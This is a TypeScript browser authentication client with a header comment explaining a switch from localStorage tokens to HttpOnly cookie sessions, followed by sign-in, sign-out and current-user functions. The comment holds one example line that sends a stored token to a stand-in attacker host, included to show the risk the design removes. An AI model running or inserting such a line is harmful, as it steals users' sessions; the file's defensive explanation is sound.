/**
 * ===========================================================================
 *  AUTH CLIENT - the browser half of sessions
 * ===========================================================================
 *
 *  WHAT REPLACED WHAT
 *    This file replaces src/lib/supabase.ts. Authentication is now argon2id
 *    and a sessions table this project owns (server sections 5.5 and 5.6),
 *    reached over three endpoints.
 *
 *  THE INTERESTING PART: THERE IS NO TOKEN IN THIS FILE
 *    Nothing here reads, stores, or sends a session token, because it CANNOT.
 *    The token lives in an HttpOnly cookie, which JavaScript is forbidden to
 *    see. The browser attaches it automatically; this code never touches it.
 *
 *    That is the entire security argument for moving off a localStorage
 *    token. With one, an attacker who gets any script onto the page steals
 *    the session in a line:
 *
 *        fetch("https://evil.example/?t=" + localStorage.getItem("token"))
 *
 *    With an HttpOnly cookie there is nothing for that line to read. The
 *    attacker can still make requests AS the user while their script runs -
 *    which is why SameSite=Strict and a Content Security Policy also matter -
 *    but they cannot take the session away with them.
 *
 *  WHY credentials: "same-origin"
 *    Cookies are not sent by fetch() unless asked for. Same-origin rather
 *    than "include" because the API is served from the same origin as the
 *    app, and "include" would send credentials cross-origin too - a wider
 *    grant than anything here needs.
 *
 *  WHAT IS DELIBERATELY MISSING
 *    Sign-up. The old client offered supabase.auth.signUp, which combined
 *    with "any valid session is an operator" meant anyone on the internet
 *    could register and reach command execution. Accounts are now created by
 *    an operator with shell access: npm run analyst -- --create.
 */

export interface AuthIdentity {
  email: string;
  duty: string;
}

async function readError(res: Response, fallback: string): Promise<string> {
  try {
    const body = await res.json();
    return typeof body?.error === "string" ? body.error : fallback;
  } catch {
    return fallback;
  }
}

/**
 * Who is signed in, or null.
 *
 * Null for 401 rather than an error: "nobody is signed in" is a normal state
 * on first load, not a failure worth showing anyone.
 */
export async function currentIdentity(): Promise<AuthIdentity | null> {
  try {
    const res = await fetch("/api/auth/me", { credentials: "same-origin" });
    if (!res.ok) return null;
    return (await res.json()) as AuthIdentity;
  } catch {
    // Offline, or the server is down. Treated as signed out, because from the
    // interface's point of view that is what it means.
    return null;
  }
}

/**
 * Sign in. Throws with a message worth showing on failure.
 *
 * The challenge token travels as a header rather than in the body (3.16), so
 * the credentials this posts are exactly the credentials and nothing else.
 * Absent when the server has no CAPTCHA configured, which is the default.
 */
export async function signIn(
  email: string,
  password: string,
  captchaToken?: string | null,
): Promise<AuthIdentity> {
  const res = await fetch("/api/auth/login", {
    method: "POST",
    credentials: "same-origin",
    headers: {
      "Content-Type": "application/json",
      ...(captchaToken ? { "X-Captcha-Token": captchaToken } : {}),
    },
    body: JSON.stringify({ email, password }),
  });

  if (!res.ok) {
    throw new Error(await readError(res, "Sign in failed."));
  }

  // The token is NOT in this response. It arrived as a Set-Cookie the browser
  // has already stored and this code cannot read.
  return (await res.json()) as AuthIdentity;
}

/**
 * Sign out.
 *
 * `everywhere` revokes every session for the account, not just this browser -
 * the thing to do when a laptop goes missing.
 */
export async function signOut(everywhere = false): Promise<void> {
  await fetch("/api/auth/logout", {
    method: "POST",
    credentials: "same-origin",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ everywhere }),
  }).catch(() => {
    // The cookie is cleared by the server's response; if the request never
    // arrived there is nothing useful to tell the user, and the interface
    // should still return to a signed-out state.
  });
}
